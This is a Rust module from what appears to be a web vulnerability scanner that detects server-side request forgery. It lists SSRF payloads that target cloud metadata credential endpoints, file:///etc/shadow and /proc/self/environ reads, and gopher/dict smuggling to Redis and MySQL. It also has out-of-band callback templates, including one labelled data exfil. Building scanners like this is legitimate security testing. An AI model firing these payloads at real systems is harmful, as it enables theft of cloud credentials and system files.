//! SSRF payloads for detecting Server-Side Request Forgery vulnerabilities.
//!
//! This module provides payloads for detecting SSRF vulnerabilities
//! that allow attackers to make requests to internal systems.

/// SSRF payloads - these are URLs that might trigger internal requests
pub const SSRF_PAYLOADS: &[&str] = &[
    // Localhost and loopback
    "http://localhost",
    "http://127.0.0.1",
    "http://0.0.0.0",
    "http://0",
    "http://127.1",
    "http://127.0.1.1",
    "http://127.0.0.0.1",
    "http://0177.0.0.1",
    "http://2130706433",
    "http://0x7f000001",
    // Internal IP ranges
    "http://192.168.1.1",
    "http://10.0.0.1",
    "http://172.16.0.1",
    "http://169.254.169.254",
    // Common internal services
    "http://internal",
    "http://intranet",
    "http://admin",
    "http://api-internal",
    "http://dev",
    "http://staging",
    "http://test",
    // File protocol (LFI via SSRF)
    "file:///etc/passwd",
    "file:///etc/shadow",
    "file:///etc/hosts",
    "file:///var/www/html",
    "file:///proc/self/environ",
    "file:///proc/self/cmdline",
    "file:///proc/version",
    "file:///proc/net/arp",
    // Cloud metadata endpoints - AWS
    "http://169.254.169.254/latest/meta-data/",
    "http://169.254.169.254/latest/meta-data/iam/security-credentials/",
    "http://169.254.169.254/latest/user-data/",
    "http://169.254.169.254/latest/dynamic/instance-identity/document/",
    // Cloud metadata endpoints - GCP
    "http://metadata.google.internal",
    "http://metadata.google.internal/computeMetadata/v1/",
    "http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token",
    // Cloud metadata endpoints - Azure
    "http://169.254.169.254/metadata/instance?api-version=2021-02-01",
    // Cloud metadata endpoints - Alibaba
    "http://100.100.100.200",
    "http://100.100.100.200/latest/meta-data/",
    // Common internal ports
    "http://10.0.0.1:53",
    "http://10.0.0.1:22",
    "http://127.0.0.1:22",
    "http://127.0.0.1:3306",
    "http://127.0.0.1:5432",
    "http://127.0.0.1:6379",
    "http://127.0.0.1:27017",
    "http://127.0.0.1:8080",
    "http://127.0.0.1:9200",
    "http://127.0.0.1:11211",
    // URL encoded
    "http://%6c%6f%63%61%6c%68%6f%73%74",
    "http://%31%32%37%2e%30%2e%30%2e%31",
    // Protocol smuggling (gopher, dict)
    "gopher://127.0.0.1:6379/_INFO",
    "dict://127.0.0.1:6379/info",
    "gopher://127.0.0.1:3306/",
];

/// OOAST payload templates - use `{OOAST_URL}` as placeholder
pub const SSRF_OAST_PAYLOADS: &[(&str, &str)] = &[
    ("{OOAST_URL}", "OOAST HTTP callback"),
    ("{OOAST_URL}/callback", "OOAST callback with path"),
    ("{OOAST_URL}:443", "OOAST HTTPS callback"),
    ("{OOAST_URL}:8080", "OOAST alt-port callback"),
    ("{OOAST_URL}/log?data=ssrf", "OOAST data exfil"),
];

/// Parameters that might be vulnerable to SSRF
pub const SSRF_PARAMS: &[&str] = &[
    "url",
    "link",
    "uri",
    "path",
    "next",
    "redirect",
    "redirect_url",
    "redirect_uri",
    "return",
    "return_url",
    "callback",
    "callback_url",
    "webhook",
    "webhook_url",
    "endpoint",
    "server",
    "host",
    "proxy",
    "proxy_url",
    "fetch",
    "fetch_url",
    "load",
    "load_url",
    "source",
    "source_url",
    "data",
    "data_url",
    "image",
    "image_url",
    "avatar",
    "avatar_url",
    "file",
    "file_url",
    "document",
    "document_url",
];

/// Headers that might be vulnerable to SSRF via header injection
pub const SSRF_HEADERS: &[&str] = &[
    "X-Forwarded-For",
    "X-Forwarded-Host",
    "X-Forwarded-Server",
    "X-Real-IP",
    "Host",
    "Referer",
    "Origin",
    "From",
];

/// Indicators that an SSRF was successful
pub const SSRF_SUCCESS_INDICATORS: &[&str] = &[
    "localhost",
    "127.0.0.1",
    "internal",
    "intranet",
    "root:x:",
    "daemon:x:",
    "bin/x:",
    "etc/passwd",
    "etc/shadow",
    "etc/group",
    "uid=",
    "gid=",
    "groups=",
    "total ",
    "drwx",
    "-rw-r",
    "command not found",
    "sh: ",
    "bash: ",
    "syntax error",
    "permission denied",
    "access denied",
    "windows",
    "microsoft",
    "volume in drive",
    "directory of ",
    "hacked",
    "test.txt",
    "secret",
    "password",
    "api_key",
    "token",
    "private",
    "metadata",
    "amazon",
    "aws",
];

/// Create SSRF payloads
pub fn create_ssrf_payloads() -> Vec<&'static str> {
    SSRF_PAYLOADS.to_vec()
}

/// Check if a URL is an internal/private IP
pub fn is_internal_ip(host: &str) -> bool {
    // Check for localhost variants
    let host_lower = host.to_lowercase();
    if host_lower == "localhost"
        || host_lower == "127.0.0.1"
        || host_lower == "0.0.0.0"
        || host_lower == "::1"
        || host_lower == "0"
    {
        return true;
    }

    // Check for private IP ranges
    if let Ok(ip) = host.parse::<std::net::IpAddr>() {
        match ip {
            std::net::IpAddr::V4(ipv4) => {
                let octets = ipv4.octets();
                // 10.0.0.0/8
                if octets[0] == 10 {
                    return true;
                }
                // 172.16.0.0/12
                if octets[0] == 172 && octets[1] >= 16 && octets[1] <= 31 {
                    return true;
                }
                // 192.168.0.0/16
                if octets[0] == 192 && octets[1] == 168 {
                    return true;
                }
                // 127.0.0.0/8
                if octets[0] == 127 {
                    return true;
                }
                // 169.254.0.0/16 (link-local)
                if octets[0] == 169 && octets[1] == 254 {
                    return true;
                }
            }
            std::net::IpAddr::V6(_) => {
                // IPv6 private ranges are more complex, skip for now
            }
        }
    }

    // Check for internal hostnames
    let internal_hostnames = &[
        "internal",
        "intranet",
        "local",
        "admin",
        "dev",
        "test",
        "staging",
        "api-internal",
    ];

    for hostname in internal_hostnames {
        if host_lower.contains(hostname) {
            return true;
        }
    }

    false
}

/// Extract URLs from JavaScript code that might be vulnerable to SSRF
pub fn extract_ssrf_candidates_from_js(js_code: &str, base_url: &str) -> Vec<String> {
    let mut candidates = Vec::new();

    // Look for fetch, XMLHttpRequest, axios, etc.
    let fetch_regex = regex::Regex::new(r#"fetch\s*\(\s*['"]([^'"]+)['"]"#).unwrap();
    let axios_regex = regex::Regex::new(r#"axios\.\w+\s*\(\s*['"]([^'"]+)['"]"#).unwrap();
    let xhr_regex = regex::Regex::new(r#"XMLHttpRequest.*open\s*\(\s*['"]([^'"]+)['"]"#).unwrap();
    let url_regex = regex::Regex::new(r#"url\s*[:=]\s*['"]([^'"]+)['"]"#).unwrap();

    for cap in fetch_regex.captures_iter(js_code) {
        candidates.push(cap.get(1).unwrap().as_str().to_string());
    }
    for cap in axios_regex.captures_iter(js_code) {
        candidates.push(cap.get(1).unwrap().as_str().to_string());
    }
    for cap in xhr_regex.captures_iter(js_code) {
        candidates.push(cap.get(1).unwrap().as_str().to_string());
    }
    for cap in url_regex.captures_iter(js_code) {
        candidates.push(cap.get(1).unwrap().as_str().to_string());
    }

    // Resolve relative URLs
    candidates
        .into_iter()
        .map(|url| {
            if url.starts_with("http") {
                url
            } else {
                format!(
                    "{}/{}",
                    base_url.trim_end_matches('/'),
                    url.trim_start_matches('/')
                )
            }
        })
        .collect()
}

/// Create SSRF payloads
pub fn create_ssrf_payloads_with_base(base_url: &str) -> Vec<String> {
    SSRF_PAYLOADS
        .iter()
        .map(|payload| {
            if payload.starts_with("http") || payload.starts_with("file") {
                payload.to_string()
            } else {
                format!("{}{}", base_url, payload)
            }
        })
        .collect()
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn ssrf_payloads_not_empty() {
        assert!(!SSRF_PAYLOADS.is_empty());
        assert!(SSRF_PAYLOADS.len() > 10);
    }

    #[test]
    fn ssrf_oast_payloads_not_empty() {
        assert!(!SSRF_OAST_PAYLOADS.is_empty());
        assert_eq!(SSRF_OAST_PAYLOADS.len(), 5);
    }

    #[test]
    fn ssrf_oast_payloads_have_placeholder() {
        for (payload, _desc) in SSRF_OAST_PAYLOADS {
            assert!(payload.contains("{OOAST_URL}"));
        }
    }

    #[test]
    fn ssrf_payloads_include_gopher() {
        assert!(SSRF_PAYLOADS.iter().any(|p| p.starts_with("gopher://")));
    }

    #[test]
    fn ssrf_payloads_include_dict() {
        assert!(SSRF_PAYLOADS.iter().any(|p| p.starts_with("dict://")));
    }

    #[test]
    fn ssrf_payloads_include_azure_metadata() {
        assert!(SSRF_PAYLOADS
            .iter()
            .any(|p| p.contains("169.254.169.254/metadata")));
    }

    #[test]
    fn ssrf_params_not_empty() {
        assert!(!SSRF_PARAMS.is_empty());
    }

    #[test]
    fn ssrf_headers_not_empty() {
        assert!(!SSRF_HEADERS.is_empty());
    }

    #[test]
    fn ssrf_success_indicators_not_empty() {
        assert!(!SSRF_SUCCESS_INDICATORS.is_empty());
    }

    #[test]
    fn is_internal_ip_localhost() {
        assert!(is_internal_ip("localhost"));
        assert!(is_internal_ip("127.0.0.1"));
        assert!(is_internal_ip("0.0.0.0"));
    }

    #[test]
    fn is_internal_ip_private_ranges() {
        assert!(is_internal_ip("10.0.0.1"));
        assert!(is_internal_ip("10.255.255.255"));
        assert!(is_internal_ip("172.16.0.1"));
        assert!(is_internal_ip("172.31.255.255"));
        assert!(is_internal_ip("192.168.0.1"));
        assert!(is_internal_ip("192.168.255.255"));
        assert!(is_internal_ip("169.254.0.1"));
    }

    #[test]
    fn is_internal_ip_not_internal() {
        assert!(!is_internal_ip("8.8.8.8"));
        assert!(!is_internal_ip("google.com"));
        assert!(!is_internal_ip("192.167.0.1"));
    }

    #[test]
    fn is_internal_ip_internal_hostnames() {
        assert!(is_internal_ip("internal.company.com"));
        assert!(is_internal_ip("admin.local"));
        assert!(is_internal_ip("dev-staging.internal"));
    }

    #[test]
    fn create_ssrf_payloads_not_empty() {
        let payloads = create_ssrf_payloads();
        assert!(!payloads.is_empty());
        assert!(payloads.len() == SSRF_PAYLOADS.len());
    }

    #[test]
    fn extract_ssrf_candidates_from_js_fetch() {
        let js = r#"
            fetch('/api/data');
            fetch("http://example.com/api");
        "#;
        let candidates = extract_ssrf_candidates_from_js(js, "http://test.com");
        assert_eq!(candidates.len(), 2);
        assert!(candidates.contains(&"http://test.com/api/data".to_string()));
        assert!(candidates.contains(&"http://example.com/api".to_string()));
    }

    #[test]
    fn extract_ssrf_candidates_from_js_axios() {
        let js = r#"axios.get('/api/users');"#;
        let candidates = extract_ssrf_candidates_from_js(js, "http://test.com");
        assert_eq!(candidates.len(), 1);
        assert_eq!(candidates[0], "http://test.com/api/users");
    }
}
